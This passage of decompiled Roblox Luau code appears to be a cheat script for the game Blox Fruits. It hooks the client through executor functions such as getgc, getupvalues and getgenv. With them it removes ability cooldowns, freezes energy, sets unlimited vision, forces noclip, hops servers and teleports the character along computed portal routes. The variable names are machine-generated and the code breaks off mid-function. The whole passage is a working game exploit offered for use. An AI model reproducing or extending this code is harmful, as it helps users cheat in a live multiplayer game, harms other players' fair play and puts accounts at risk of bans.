		return true
	end

	function GetM(key)
		GetInventory()
		local realKidInventoryCache = getgenv().RealKidInventoryCache
		return type(realKidInventoryCache) == "table"
			and type(realKidInventoryCache.Materials) == "table"
			and tonumber(realKidInventoryCache.Materials[key])
			or 0
	end

	function getInfinity_Ability(p, p2)
		if not Root then
			return
		end

		if p == "Soru" and p2 then
			for _, value in next, getgc() do
				if not (plr.Character.Soru and typeof(value) == "function" and getfenv(value).script == plr.Character.Soru) then
					continue
				end

				for _, value2 in next, getupvalues(value) do
					if typeof(value2) ~= "table" then
						continue
					end

					repeat
						task.wait(Sec)
						value2.LastUse = 0
					until plr.Character.Humanoid.Health <= 0
				end
			end
		elseif p == "Energy" and p2 then
			plr.Character.Energy.Changed:connect(function()
				if not p2 then
					return
				end

				plr.Character.Energy.Value = Energy
			end)
		else
			if p ~= "Observation" or not p2 then
				return
			end

			plr.VisionRadius.Value = 1e999
		end
	end

	function FetchPublicServers()
		local __serverBrowser = replicated:WaitForChild("__ServerBrowser")
		local result = {}
		local count = 0

		for i = 1, 100 do
			task.delay(i / 50, function()
				local total = 1
				local v9 = total
				local v10 = 4
				local v11 = 1
				local success, result2

				while true do
					success, result2 = pcall(function()
						return __serverBrowser:InvokeServer(i)
					end)

					if success then
						break
					end

					if v9 < 4 then
						task.wait(0.5)
					end

					total += v11

					if total <= v10 then
						v9 = total
					else
						break
					end
				end

				if success then
					for k, v12 in pairs(result2 or {}) do
						result[k] = v12
					end
				end

				count += 1
			end)
		end

		repeat
			task.wait()
		until count >= 100

		return __serverBrowser, result
	end

	function Hop()
		local v9, v10 = FetchPublicServers()
		local maxPlayers = game.Players.MaxPlayers

		if not _G.HoppedServers then
			_G.HoppedServers = {}
		end

		local v11
		local v12 = 1e999

		for k, v13 in pairs(v10) do
			local count = tonumber(v13.Count) or 999

			if not (count < v12) or not (count < maxPlayers) or _G.HoppedServers[k] then
				continue
			end

			v11 = k
			v12 = count
		end

		if v11 then
			_G.HoppedServers[v11] = true
			pcall(function()
				v9:InvokeServer("teleport", v11)
			end)
		else
			_G.HoppedServers = {}
		end
	end

	Players = require(replicated.Notification)
	local display = Players.Display
	local realKidRawNotice = Instance.new("BindableEvent")
	getgenv().RealKidRawNotice = realKidRawNotice

	function Players.Display(token, ...)
		if type(token.Text) ~= "string" then
			return display(token, ...)
		end

		realKidRawNotice:Fire(token.Text, token.Duration)
		return display(token, ...)
	end

	local v9
	Players = game:GetService("ReplicatedStorage")
	Players.Remotes:WaitForChild("QuestUpdate").OnClientEvent:Connect(function(p)
		v9 = p
	end)

	local function v10(key, p)
		local info = v9 and v9.InternalQuestName == "Custom" and v9.Info

		if not info then
			return info
		end

		local task = info.Task

		if not task then
			return task
		end

		local selected = info.Task[key] == 1

		if not selected then
			return selected
		end

		local name = info.Name
		local v11 = if p then "Elite:" .. key else key
		local selected2 = name == v11

		if not selected2 then
			return selected2
		end

		local v12 = not p

		if not p then
			return v12
		end

		return info.Elite == key
	end

	local function v12()
		local playerGui = plr.PlayerGui

		for _, childName in ipairs({ "HUDRoot", "Root", "HUD", "CoreSafeArea", "QuestWindow" }) do
			if playerGui then
				playerGui = playerGui:FindFirstChild(childName)
			end
		end

		local title_1 = playerGui and playerGui:FindFirstChild("Title_1")

		if not (playerGui and playerGui.Visible and title_1) then
			local trackedQuestFrame = plr.PlayerGui:FindFirstChild("TrackedQuestFrame")
			local frame = trackedQuestFrame and trackedQuestFrame:FindFirstChild("Frame")
			local header = frame and frame:FindFirstChild("header")
			local textLabel = header and header:FindFirstChild("textLabel")
			local visible = frame and frame.Visible

			if not textLabel then
				return visible, ""
			end

			local text = textLabel.Text

			if not text then
				return visible, ""
			end

			return visible, text
		end

		return true, title_1.Text
	end

	local function v13(p, p2, p3)
		local info = v9 and (not p2 or v9.InternalQuestName == p2) and v9.Info

		if not info then
			return info
		end

		local task = info.Task

		if not task then
			return task
		end

		local selected = info.Task[tostring(p)] ~= nil

		if not selected then
			return selected
		end

		local v11 = not p3

		if not p3 then
			return v11
		end

		return info.Task[tostring(p)] == p3
	end

	local v11 = false
	local v16
	local v17 = 0
	local v18
	Vector3.new(0, 0, 0)
	local v20 = Vector3.new(0, 0, 0)
	local v135
	local v136 = 0
	local v137 = -1e999
	local v138
	local v139 = 1
	local v140 = 321572061

	local function v141()
		local workspace = workspace

		if v140 == 159225625 then
			local v19 = v140
			v140 = bit32.bxor(v19, 1533570511)
		end

		local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
		local locations = worldOrigin and worldOrigin:FindFirstChild("Locations")
		local freezingHydraIsland = locations and locations:FindFirstChild("Freezing Hydra Island")

		if freezingHydraIsland ~= v138 then
			v138 = freezingHydraIsland
			v139 = 1
		end

		local autoHydraLantern = _G.AutoHydraLantern

		if not autoHydraLantern then
			return autoHydraLantern
		end

		local world3 = World3

		if not world3 then
			return world3
		end

		local selected = freezingHydraIsland ~= nil

		if not selected then
			return selected
		end

		return v139 <= 4
	end

	local function v19()
		local ripIndraTitleCache = getgenv().RipIndraTitleCache

		if type(ripIndraTitleCache) ~= "table" or ripIndraTitleCache.JobId ~= game.JobId then
			if #GetInventory() ~= 0 then
				local realKidInventoryCache = getgenv().RealKidInventoryCache
				local shadowSovereign = type(realKidInventoryCache) == "table"
					and type(realKidInventoryCache.ByName) == "table"
					and realKidInventoryCache.ByName["Shadow Sovereign"]
				local value = type(shadowSovereign) == "table" and (shadowSovereign.Type == "Title" or false)
				local getgenv = getgenv()
				getgenv.RipIndraTitleCache = { Value = value, JobId = game.JobId }
				return value
			end

			return nil
		end

		return ripIndraTitleCache.Value
	end

	local part3 = Instance.new("Part")
	part3.Name = "_TpGhost"
	part3.Size = Vector3.new(1, 1, 1)
	part3.Anchored = true
	part3.CanCollide = false
	part3.CanTouch = false
	part3.Transparency = 1
	part3.Parent = workspace
	local v144 = false
	local v145
	local v146
	local v147 = {}
	v147.TargetY = nil
	v147.DangerUntil = 0

	local function v148()
		v144 = false
		v145 = nil
		v147.TargetY = nil

		if not v146 then
			return
		end

		v146:Disconnect()
		v146 = nil
	end

	local function v149(p)
		if v146 then
			v146:Disconnect()
		end

		v145 = p
		v144 = true
		local v21 = part3.Position
		v146 = RunSer.Heartbeat:Connect(function(dt)
			if v144 then
				local character = plr.Character
				local humanoidRootPart = character and character:FindFirstChild("HumanoidRootPart")
				local humanoid = character and character:FindFirstChildOfClass("Humanoid")

				if not (humanoidRootPart and humanoid) then
					v148()
				elseif humanoid.Health <= 0 then
					v148()
				elseif
					v145
					and (not humanoid.Sit or humanoid.SeatPart ~= v145:FindFirstChildWhichIsA("VehicleSeat", true))
				then
					local v22 = v18
					v18 = nil

					if v22 then
						v22:Cancel()
					end

					v148()
				elseif v145 and v145.Parent and v145.PrimaryPart then
					local primaryPart = v145.PrimaryPart
					local position = part3.Position
					local v22 = position - v21
					v21 = position
					local v23 = (v147.TargetY or position.Y) - primaryPart.Position.Y
					local v24 = math.abs(v23) > 1

					if v24 then
						if v18 and v18.PlaybackState == Enum.PlaybackState.Playing then
							v18:Pause()
						end
					elseif v18 and v18.PlaybackState == Enum.PlaybackState.Paused then
						v18:Play()
					end

					local v25 = getgenv().BoatSpeed * (dt or 1 / 60)
					local v26 = math.clamp(v23, -v25, v25)
					local vector3 = v24 and Vector3.new(0, 0, 0) or Vector3.new(v22.X, 0, v22.Z)
					local v27 = vector3.Magnitude > 0
						and CFrame.lookAt(Vector3.new(0, 0, 0), vector3).Rotation * CFrame.Angles(0, 1.5707963267948966, 0)
						or primaryPart.CFrame.Rotation
					local v28 = primaryPart.Position + vector3 + Vector3.new(0, v26, 0)
					primaryPart.CFrame = CFrame.new(v28) * v27
					primaryPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
					primaryPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
				elseif (humanoidRootPart.Position - part3.Position).Magnitude > 200 then
					local v22 = v18
					v18 = nil

					if v22 then
						v22:Cancel()
					end

					v20 = Vector3.new(0, 0, 0)
					part3.CFrame = humanoidRootPart.CFrame
					v136 = tick() + 0.75
					v148()
				else
					humanoidRootPart.CFrame = CFrame.new(part3.Position) * humanoidRootPart.CFrame.Rotation
				end
			end
		end)
	end

	pcall(function()
		local v21 = {}
		local descendantAddedConnection
		local descendantRemovingConnection
		local v22 = false

		local function onCharacterAdded(folder)
			if descendantAddedConnection then
				descendantAddedConnection:Disconnect()
			end

			if descendantRemovingConnection then
				descendantRemovingConnection:Disconnect()
			end

			v21 = {}

			local function onDescendantAdded(part)
				if not part:IsA("BasePart") then
					return
				end

				v21[part] = part.CanCollide
			end

			descendantAddedConnection = folder.DescendantAdded:Connect(onDescendantAdded)
			descendantRemovingConnection = folder.DescendantRemoving:Connect(function(descendant)
				v21[descendant] = nil
			end)

			for _, descendant in ipairs(folder:GetDescendants()) do
				onDescendantAdded(descendant)
			end
		end

		plr.CharacterAdded:Connect(onCharacterAdded)

		if plr.Character then
			onCharacterAdded(plr.Character)
		end

		RunSer.Stepped:Connect(function()
			if v22 and not (_G.CharacterNoclip or v18 or v11 or shouldTween or v144) then
				local v23 = v21

				for k, canCollide in pairs(v23) do
					k.CanCollide = canCollide
				end
			end

			v22 = _G.CharacterNoclip == true

			if v18 or v11 or _G.CharacterNoclip or v144 or shouldTween then
				local getgenv = getgenv()
				getgenv.NoClip = true
				local v23 = v21

				for k in pairs(v23) do
					if k.CanCollide then
						k.CanCollide = false
					end
				end
			else
				local getgenv = getgenv()
				getgenv.NoClip = false
			end
		end)
	end)

	local function v150(instance, position)
		local boundingBox, size = instance:GetBoundingBox()
		local pointToObjectSpace = boundingBox:PointToObjectSpace(position)
		local selected = math.abs(pointToObjectSpace.X) <= size.X / 2

		if not selected then
			return selected
		end

		local selected2 = math.abs(pointToObjectSpace.Y) <= size.Y / 2

		if not selected2 then
			return selected2
		end

		return math.abs(pointToObjectSpace.Z) <= size.Z / 2
	end

	function _tp(cframe, p)
		local v21
		local gate

		if tick() < v136 then
			return
		end

		local character = plr.Character

		if not character then
			return
		end

		if not character:FindFirstChild("HumanoidRootPart") then
			return
		end

		if not character:FindFirstChild("Humanoid") then
			return
		end

		if character.Humanoid.Health <= 0 then
			return
		end

		if v11 then
			return
		end

		local humanoidRootPart = character.HumanoidRootPart
		v137 = tick()

		if p or not character.Humanoid.Sit then
			if v135 ~= character then
				local vector3 = Vector3.new(0, 0, 0)
				v135 = character
				v20 = vector3

				if v18 then
					v18:Cancel()
					v18 = nil
				end

				v148()
				character.Humanoid.Died:Connect(function()
					if v135 ~= character then
						return
					else
						for _, child in ipairs(workspace.Enemies:GetChildren()) do
							local humanoidRootPart2 = child:FindFirstChild("HumanoidRootPart")
							local dutditattach = humanoidRootPart2 and humanoidRootPart2:FindFirstChild("dutditattach")

							if dutditattach then
								dutditattach:Destroy()
							end
						end

						local v22 = v18
						v18 = nil

						if v22 then
							v22:Cancel()
						end

						v148()
						v20 = Vector3.new(0, 0, 0)
						local humanoidRootPart2 = character:FindFirstChild("HumanoidRootPart")

						if not humanoidRootPart2 then
							return
						end

						part3.CFrame = humanoidRootPart2.CFrame
					end
				end)
			end

			local position = typeof(cframe) == "CFrame" and cframe.Position or cframe
			local cframe2 = CFrame.new(3028.83, 2281.17, -7324.77)
			local v22 = CFrame.new(28605.33, 14896.82, 104.97)
			local dracoTrial = workspace:FindFirstChild("Map") and workspace.Map:FindFirstChild("DracoTrial")

			if dracoTrial then
				dracoTrial = v150(dracoTrial, humanoidRootPart.Position)
			end

			local v23 = if dracoTrial then not dracoTrial else position.Y > 10000
			local usePortalTP

			if v23 and humanoidRootPart.Position.Y <= 10000 then
				if (humanoidRootPart.Position - cframe2.Position).Magnitude > 5 then
					v22 = cframe2
					usePortalTP = getgenv().UsePortalTP
					local getgenv_2 = getgenv()
					getgenv_2.UsePortalTP = false
					_tp(v22)
					local getgenv = getgenv()
					getgenv.UsePortalTP = usePortalTP
				else
					v11 = true

					if v18 then
						v18:Cancel()
						v18 = nil
					end

					v148()
					local mapStash = replicated:FindFirstChild("MapStash")
					local templeofTime = mapStash and mapStash:FindFirstChild("Temple of Time")

					if templeofTime then
						local map = workspace:FindFirstChild("Map") or Instance.new("Folder", workspace)
						map.Name = "Map"
						templeofTime.Parent = map
					end

					pcall(function()
						return replicated.Remotes.CommF_:InvokeServer("RaceV4Progress", "Check")
					end)
					pcall(function()
						return replicated.Remotes.CommF_:InvokeServer("RaceV4Progress", "Teleport")
					end)
					task.wait(1)
					v11 = false
				end
			elseif dracoTrial or not (position.Y <= 10000 and humanoidRootPart.Position.Y > 10000) then
				if
					position.Y < -1000 and humanoidRootPart.Position.Y > -1000
					or position.Y > -1000 and humanoidRootPart.Position.Y < -1000
				then
					if position.Y < -1000 then
						local cframe3 = CFrame.new(-16270, 25, 1379)

						if (humanoidRootPart.Position - cframe3.Position).Magnitude > 50 then
							_tp(cframe3)
						else
							v11 = true

							if v18 then
								v18:Cancel()
								v18 = nil
							end

							v148()
							v20 = Vector3.new(0, 0, 0)
							replicated.Modules.Net["RF/SubmarineWorkerSpeak"]:InvokeServer("TravelToSubmergedIsland")
							task.wait(1)
							v11 = false
						end
					else
						local cframe3 = CFrame.new(11427, -2155, 9730)

						if (humanoidRootPart.Position - cframe3.Position).Magnitude > 50 then
							_tp(cframe3)
						else
							v11 = true

							if v18 then
								v18:Cancel()
								v18 = nil
							end

							v148()
							v20 = Vector3.new(0, 0, 0)
							replicated.Modules.Net["RF/SubmarineTransportation"]:InvokeServer(
								"InitiateTeleport",
								"Tiki Outpost"
							)
							task.wait(1)
							v11 = false
						end
					end
				else
					local magnitude = (position - humanoidRootPart.Position).Magnitude

					if _G.InstantTP and magnitude > 3500 and not (p or character.Humanoid.Sit) then
						local worldOrigin = workspace:FindFirstChild("_WorldOrigin")
						local locations = worldOrigin and worldOrigin:FindFirstChild("Locations")

						local function fn(position2)
							if not locations then
								return nil
							end

							for _, part in ipairs(locations:GetChildren()) do
								local mesh = part:FindFirstChild("Mesh")

								if
									part:IsA("BasePart")
									and mesh
									and (position2 - part.Position).Magnitude <= mesh.Scale.X
								then
									return part
								end
							end

							return nil
						end

						local v24 = fn(position)
						local lastSpawnPoint = plr:FindFirstChild("Data") and plr.Data:FindFirstChild("LastSpawnPoint")
						local playerSpawns = worldOrigin and worldOrigin:FindFirstChild("PlayerSpawns")
						local child = playerSpawns
							and lastSpawnPoint
							and playerSpawns:FindFirstChild(lastSpawnPoint.Value, true)
						local part = child and child:FindFirstChild("Part")
						local v25 = v24
							and part
							and fn(humanoidRootPart.Position) ~= v24
							and fn(part.Position) ~= v24
							and lastSpawnPoint.Value ~= "SubmergedIsland"
						local name = v24 and v24.Name:lower() or ""

						if v24 and ({
							["Mirage Island"] = true,
							["Kitsune Island"] = true,
							["Prehistoric Island"] = true,
							["Frozen Dimension"] = true,
							["Cursed Ship"] = true,
							["Dark Ares"] = true,
							["Dark Arena"] = true,
						})[v24.Name] then
							v25 = false
						end

						if name:find("dimension") or name:find("submerged") or name:find("under") then
							v25 = false
						elseif name == "sealed cavern" then
							v25 = false
						end

						local ipairs2 = ipairs
						local plr2 = plr
						local v26 = table.pack(plr2:FindFirstChild("Backpack"))
						local v27 = { character }
						table.move(v26, 1, v26.n, 2, v27)
						gate = v25
						local v28 = {
							["Holy Torch"] = true,
							["Special Microchip"] = true,
							["God's Chalice"] = true,
							["Fist of Darkness"] = true,
							["Sweet Chalice"] = true,
							["Hallow Essence"] = true,
							["Flower 1"] = true,
							["Flower 2"] = true,
							["Flower 3"] = true,
						}

						for _, v29 in ipairs2(v27) do
							for _, child2 in ipairs(v29:GetChildren()) do
								gate = child2.Name

								if v28[gate] then
									v25 = false
								end
							end
						end

						local inCombat = plr.PlayerGui:FindFirstChild("Main")
							and plr.PlayerGui.Main:FindFirstChild("InCombat")
						local gravityGravity, v30

						if inCombat and inCombat.Visible then
							local text = inCombat:IsA("TextLabel") and inCombat.Text
								or inCombat:FindFirstChildOfClass("TextLabel")
								and inCombat:FindFirstChildOfClass("TextLabel").Text
								or ""

							if not (text:find("Bounty") or text:find("risk")) and v25 then
								gravityGravity = character:FindFirstChild("Gravity-Gravity")
									or plr:FindFirstChild("Backpack") and plr.Backpack:FindFirstChild("Gravity-Gravity")

								if gravityGravity and gravityGravity:IsA("Tool") then
									local v30 = gravityGravity.Parent == character
									return
								end
							end
						elseif v25 then
							gravityGravity = character:FindFirstChild("Gravity-Gravity")
								or plr:FindFirstChild("Backpack") and plr.Backpack:FindFirstChild("Gravity-Gravity")

							if gravityGravity and gravityGravity:IsA("Tool") then
								local v30 = gravityGravity.Parent == character
								return
							end
						end
					end

					local v24 = getgenv().UsePortalTP

					if CheckSea(2) and plr.Data.Level.Value <= 1000 then
						v24 = false
					end

					if v24 and CheckSea(3) and v19() ~= true then
						v24 = false
					end

					if character.Humanoid.Sit then
						v24 = false
					elseif getgenv().PortalCooldown and tick() < getgenv().PortalCooldown then
						v24 = false
					end

					if v24 and magnitude > 2000 then
						local v25, remote, set, v26, v27, v28, v29, v31, v32, v33, v34, v35, v36, v37, v38, v39, v40, position2, v41, v42, v43, v44, v45, v46, metatable, v47, v48, v49, v50, v51, v52, metatable2, v53

						if CheckSea(1) then
							gate = {
								name = "Sea1Pair1AToB",
								gate = CFrame.new(-6024.18, 5471.35, 2218.09),
								remote = Vector3.new(-4166.60986328125, 1093.697998046875, -347.1622619628906),
							}
							v25 = {
								gate,
								{
									name = "Sea1Pair2AToB",
									gate = CFrame.new(4041.83, -3.07, -1810.55),
									remote = Vector3.new(61167.359375, -2.930000066757202, 1950.9100341796875),
									next = 3,
								},
								{
									name = "Sea1Pair2BToA",
									gate = CFrame.new(61167.36, -2.93, 1950.91),
									remote = Vector3.new(2069417 / 512, -3.069999933242798, -1810.550048828125),
									next = 2,
								},
							}
							remote = nil

							if v25 then
								set = {}
								v26 = {}
								v27 = {}

								for i, v57 in ipairs(v25) do
									v26[i] = (humanoidRootPart.Position - v57.gate.Position).Magnitude
									v27[i] = i
								end

								v28 = #v25
								v22 = nil
								v29 = 1e999
								v31 = 1

								if v31 <= v28 then
									v32 = 1

									while true do
										v33 = #v25
										v34 = 1
										v35 = nil
										v36 = 1

										if v36 <= v33 then
											v37 = 0
										else
											v37 = 1
										end

										local v54 = 0

										while true do
											if v37 == 0 then
												v38 = v36

												if not set[v38] then
													if v35 then
														if v26[v38] < v26[v35] then
															v35 = v38
														end
													else
														v35 = v38
													end
												end

												v36 += v34

												if v36 <= v33 then
													v37 = 0
												else
													v37 = 1
												end
											else
												set[v35] = true
												v39 = v25[v35]
												v40 = v25[v39.next]
												position2 = v40 and v40.gate.Position or v39.remote
												v41 = v26[v35] + (position - position2).Magnitude

												if v41 < v29 then
													v42 = v25[v27[v35]]
													remote = v42.remote
													v22 = v42.gate
													v43, v44, v45 = ipairs(v25)

													if type(v43) == "function" then
														v46 = v43
														v43 = v44
													else
														metatable = getmetatable(v43)
														v47 = type(metatable) == "table" and rawget(metatable, "__iter")

														if v47 then
															v46, v43, v45 = v47(v43)
														else
															v46 = next
															v45 = nil
														end
													end

													local v55 = 0

													while true do
														v45, v48 = v46(v43, v45)

														if v45 == nil then
															v55 = 1
															break
														end

														gate = v26[v35] + (position2 - v48.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															v55 = 2
															break
														end
													end

													if v55 == 1 then
														v36 = v31 + v32

														if not (v36 <= v28) then
															v29 = v41
															break
														end

														v33 = #v25
														v34 = 1
														v35 = nil
														v38 = 1

														if v38 <= v33 then
															v29 = v41
															v31 = v36
															v36 = v38

															if not set[v38] then
																if v35 then
																	if v26[v38] < v26[v35] then
																		v35 = v38
																	end
																else
																	v35 = v38
																end
															end

															v36 += v34

															if v36 <= v33 then
																v37 = 0
																continue
															end
														else
															v29 = v41
															v31 = v36
														end

														v37 = 1
														continue
													elseif v55 == 2 then
														while true do
															if v49 == 0 then
																v45, v50 = v46(v43, v45)

																if v45 == nil then
																	break
																end

																gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

																if set[v45] then
																	v21 = v45
																else
																	v21 = v45
																	v49 = 1
																	continue
																end
															elseif gate < v26[v21] then
																v51 = v27[v35]
																v26[v21] = gate
																v27[v21] = v51
															end

															v49 = 0
														end

														v31 += v32

														if v31 <= v28 then
															v29 = v41
															v54 = 1
														else
															v29 = v41
														end

														break
													end

													break
												end

												v43, v52, v45 = ipairs(v25)

												if type(v43) == "function" then
													v46 = v43
													v43 = v52
												else
													metatable2 = getmetatable(v43)
													v53 = type(metatable2) == "table" and rawget(metatable2, "__iter")

													if v53 then
														v46, v43, v45 = v53(v43)
													else
														v46 = next
														v45 = nil
													end
												end

												v41 = v29
												v49 = 0

												while true do
													if v49 == 0 then
														v45, v50 = v46(v43, v45)

														if v45 == nil then
															break
														end

														gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															continue
														end
													elseif gate < v26[v21] then
														v51 = v27[v35]
														v26[v21] = gate
														v27[v21] = v51
													end

													v49 = 0
												end

												v31 += v32

												if v31 <= v28 then
													v29 = v41
													v54 = 1
												else
													v29 = v41
												end

												break
											end
										end

										if v54 == 1 then
											continue
										end

										break
									end
								end

								if magnitude - 1000 <= v29 then
									remote = nil
									v22 = nil
								end
							else
								v22 = nil
							end
						elseif CheckSea(2) then
							v25 = {
								{
									name = "Sea2PairAToB",
									gate = CFrame.new(-6501.28, 83.46, -124.42),
									remote = Vector3.new(922.8900146484375, 125.36000061035156, 8407895 / 256),
									next = 2,
								},
								{
									name = "Sea2PairBToA",
									gate = CFrame.new(922.89, 125.36, 32843.34),
									remote = Vector3.new(-6501.27978515625, 83.45999908447266, -124.41999816894531),
									next = 1,
								},
							}
							remote = nil

							if v25 then
								set = {}
								v26 = {}
								v27 = {}

								for i, v57 in ipairs(v25) do
									v26[i] = (humanoidRootPart.Position - v57.gate.Position).Magnitude
									v27[i] = i
								end

								v28 = #v25
								v22 = nil
								v29 = 1e999
								v31 = 1

								if v31 <= v28 then
									v32 = 1

									while true do
										v33 = #v25
										v34 = 1
										v35 = nil
										v36 = 1

										if v36 <= v33 then
											v37 = 0
										else
											v37 = 1
										end

										local v54 = 0

										while true do
											if v37 == 0 then
												v38 = v36

												if not set[v38] then
													if v35 then
														if v26[v38] < v26[v35] then
															v35 = v38
														end
													else
														v35 = v38
													end
												end

												v36 += v34

												if v36 <= v33 then
													v37 = 0
												else
													v37 = 1
												end
											else
												set[v35] = true
												v39 = v25[v35]
												v40 = v25[v39.next]
												position2 = v40 and v40.gate.Position or v39.remote
												v41 = v26[v35] + (position - position2).Magnitude

												if v41 < v29 then
													v42 = v25[v27[v35]]
													remote = v42.remote
													v22 = v42.gate
													v43, v44, v45 = ipairs(v25)

													if type(v43) == "function" then
														v46 = v43
														v43 = v44
													else
														metatable = getmetatable(v43)
														v47 = type(metatable) == "table" and rawget(metatable, "__iter")

														if v47 then
															v46, v43, v45 = v47(v43)
														else
															v46 = next
															v45 = nil
														end
													end

													local v55 = 0

													while true do
														v45, v48 = v46(v43, v45)

														if v45 == nil then
															v55 = 1
															break
														end

														gate = v26[v35] + (position2 - v48.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															v55 = 2
															break
														end
													end

													if v55 == 1 then
														v36 = v31 + v32

														if not (v36 <= v28) then
															v29 = v41
															break
														end

														v33 = #v25
														v34 = 1
														v35 = nil
														v38 = 1

														if v38 <= v33 then
															v29 = v41
															v31 = v36
															v36 = v38

															if not set[v38] then
																if v35 then
																	if v26[v38] < v26[v35] then
																		v35 = v38
																	end
																else
																	v35 = v38
																end
															end

															v36 += v34

															if v36 <= v33 then
																v37 = 0
																continue
															end
														else
															v29 = v41
															v31 = v36
														end

														v37 = 1
														continue
													elseif v55 == 2 then
														while true do
															if v49 == 0 then
																v45, v50 = v46(v43, v45)

																if v45 == nil then
																	break
																end

																gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

																if set[v45] then
																	v21 = v45
																else
																	v21 = v45
																	v49 = 1
																	continue
																end
															elseif gate < v26[v21] then
																v51 = v27[v35]
																v26[v21] = gate
																v27[v21] = v51
															end

															v49 = 0
														end

														v31 += v32

														if v31 <= v28 then
															v29 = v41
															v54 = 1
														else
															v29 = v41
														end

														break
													end

													break
												end

												v43, v52, v45 = ipairs(v25)

												if type(v43) == "function" then
													v46 = v43
													v43 = v52
												else
													metatable2 = getmetatable(v43)
													v53 = type(metatable2) == "table" and rawget(metatable2, "__iter")

													if v53 then
														v46, v43, v45 = v53(v43)
													else
														v46 = next
														v45 = nil
													end
												end

												v41 = v29
												v49 = 0

												while true do
													if v49 == 0 then
														v45, v50 = v46(v43, v45)

														if v45 == nil then
															break
														end

														gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

														if set[v45] then
															v21 = v45
														else
															v21 = v45
															v49 = 1
															continue
														end
													elseif gate < v26[v21] then
														v51 = v27[v35]
														v26[v21] = gate
														v27[v21] = v51
													end

													v49 = 0
												end

												v31 += v32

												if v31 <= v28 then
													v29 = v41
													v54 = 1
												else
													v29 = v41
												end

												break
											end
										end

										if v54 == 1 then
											continue
										end

										break
									end
								end

								if magnitude - 1000 <= v29 then
									remote = nil
									v22 = nil
								end
							else
								v22 = nil
							end
						elseif CheckSea(3) then
							local v54 = {
								name = "CastleToHydra",
								gate = CFrame.new(-5027.03, 317.79, -3206.7),
								remote = Vector3.new(5650.9501953125, 1020.5700073242188, -350.3800048828125),
								next = 2,
							}
							local v55 = {
								name = "HydraToCastle",
								gate = CFrame.new(5650.95, 1020.57, -350.38),
								remote = Vector3.new(-5027.02978515625, 317.7900085449219, -3206.699951171875),
								next = 1,
							}
							gate = CFrame.new(-5059.82, 326.79, -3192.29)
							v25 = {
								v54,
								v55,
								{
									name = "CastleToMansion",
									gate = gate,
									remote = Vector3.new(-6381363 / 512, 386.6199951171875, -3873833 / 512),
									next = 4,
								},
								{
									name = "MansionToCastle",
									gate = CFrame.new(-12463.6, 386.62, -7566.08),
									remote = Vector3.new(-5059.81982421875, 326.7900085449219, -3192.2900390625),
									next = 3,
								},
							}

							if GetIn("Liberator of the Sky") then
								table.insert(v25, {
									name = "CastleToTiki",
									gate = CFrame.new(-5095.44, 316.79, -3175.76),
									remote = Vector3.new(-8601779 / 512, 60.2599983215332, 290.2200012207031),
									next = 6,
								})
								table.insert(v25, {
									name = "TikiToCastle",
									gate = CFrame.new(-16800.35, 60.26, 290.22),
									remote = Vector3.new(-5095.43994140625, 316.7900085449219, -3175.760009765625),
									next = 5,
								})
							end

							remote = nil
							set = {}
							v26 = {}
							v27 = {}

							for i, v57 in ipairs(v25) do
								v26[i] = (humanoidRootPart.Position - v57.gate.Position).Magnitude
								v27[i] = i
							end

							v28 = #v25
							v22 = nil
							v29 = 1e999
							v31 = 1

							if v31 <= v28 then
								v32 = 1

								while true do
									v33 = #v25
									v34 = 1
									v35 = nil
									v36 = 1

									if v36 <= v33 then
										v37 = 0
									else
										v37 = 1
									end

									local v57 = 0

									while true do
										if v37 == 0 then
											v38 = v36

											if not set[v38] then
												if v35 then
													if v26[v38] < v26[v35] then
														v35 = v38
													end
												else
													v35 = v38
												end
											end

											v36 += v34

											if v36 <= v33 then
												v37 = 0
											else
												v37 = 1
											end
										else
											set[v35] = true
											v39 = v25[v35]
											v40 = v25[v39.next]
											position2 = v40 and v40.gate.Position or v39.remote
											v41 = v26[v35] + (position - position2).Magnitude

											if v41 < v29 then
												v42 = v25[v27[v35]]
												remote = v42.remote
												v22 = v42.gate
												v43, v44, v45 = ipairs(v25)

												if type(v43) == "function" then
													v46 = v43
													v43 = v44
												else
													metatable = getmetatable(v43)
													v47 = type(metatable) == "table" and rawget(metatable, "__iter")

													if v47 then
														v46, v43, v45 = v47(v43)
													else
														v46 = next
														v45 = nil
													end
												end

												local v58 = 0

												while true do
													v45, v48 = v46(v43, v45)

													if v45 == nil then
														v58 = 1
														break
													end

													gate = v26[v35] + (position2 - v48.gate.Position).Magnitude

													if set[v45] then
														v21 = v45
													else
														v21 = v45
														v49 = 1
														v58 = 2
														break
													end
												end

												if v58 == 1 then
													v36 = v31 + v32

													if not (v36 <= v28) then
														v29 = v41
														break
													end

													v33 = #v25
													v34 = 1
													v35 = nil
													v38 = 1

													if v38 <= v33 then
														v29 = v41
														v31 = v36
														v36 = v38

														if not set[v38] then
															if v35 then
																if v26[v38] < v26[v35] then
																	v35 = v38
																end
															else
																v35 = v38
															end
														end

														v36 += v34

														if v36 <= v33 then
															v37 = 0
															continue
														end
													else
														v29 = v41
														v31 = v36
													end

													v37 = 1
													continue
												elseif v58 == 2 then
													while true do
														if v49 == 0 then
															v45, v50 = v46(v43, v45)

															if v45 == nil then
																break
															end

															gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

															if set[v45] then
																v21 = v45
															else
																v21 = v45
																v49 = 1
																continue
															end
														elseif gate < v26[v21] then
															v51 = v27[v35]
															v26[v21] = gate
															v27[v21] = v51
														end

														v49 = 0
													end

													v31 += v32

													if v31 <= v28 then
														v29 = v41
														v57 = 1
													else
														v29 = v41
													end

													break
												end

												break
											end

											v43, v52, v45 = ipairs(v25)

											if type(v43) == "function" then
												v46 = v43
												v43 = v52
											else
												metatable2 = getmetatable(v43)
												v53 = type(metatable2) == "table" and rawget(metatable2, "__iter")

												if v53 then
													v46, v43, v45 = v53(v43)
												else
													v46 = next
													v45 = nil
												end
											end

											v41 = v29
											v49 = 0

											while true do
												if v49 == 0 then
													v45, v50 = v46(v43, v45)

													if v45 == nil then
														break
													end

													gate = v26[v35] + (position2 - v50.gate.Position).Magnitude

													if set[v45] then
														v21 = v45
													else
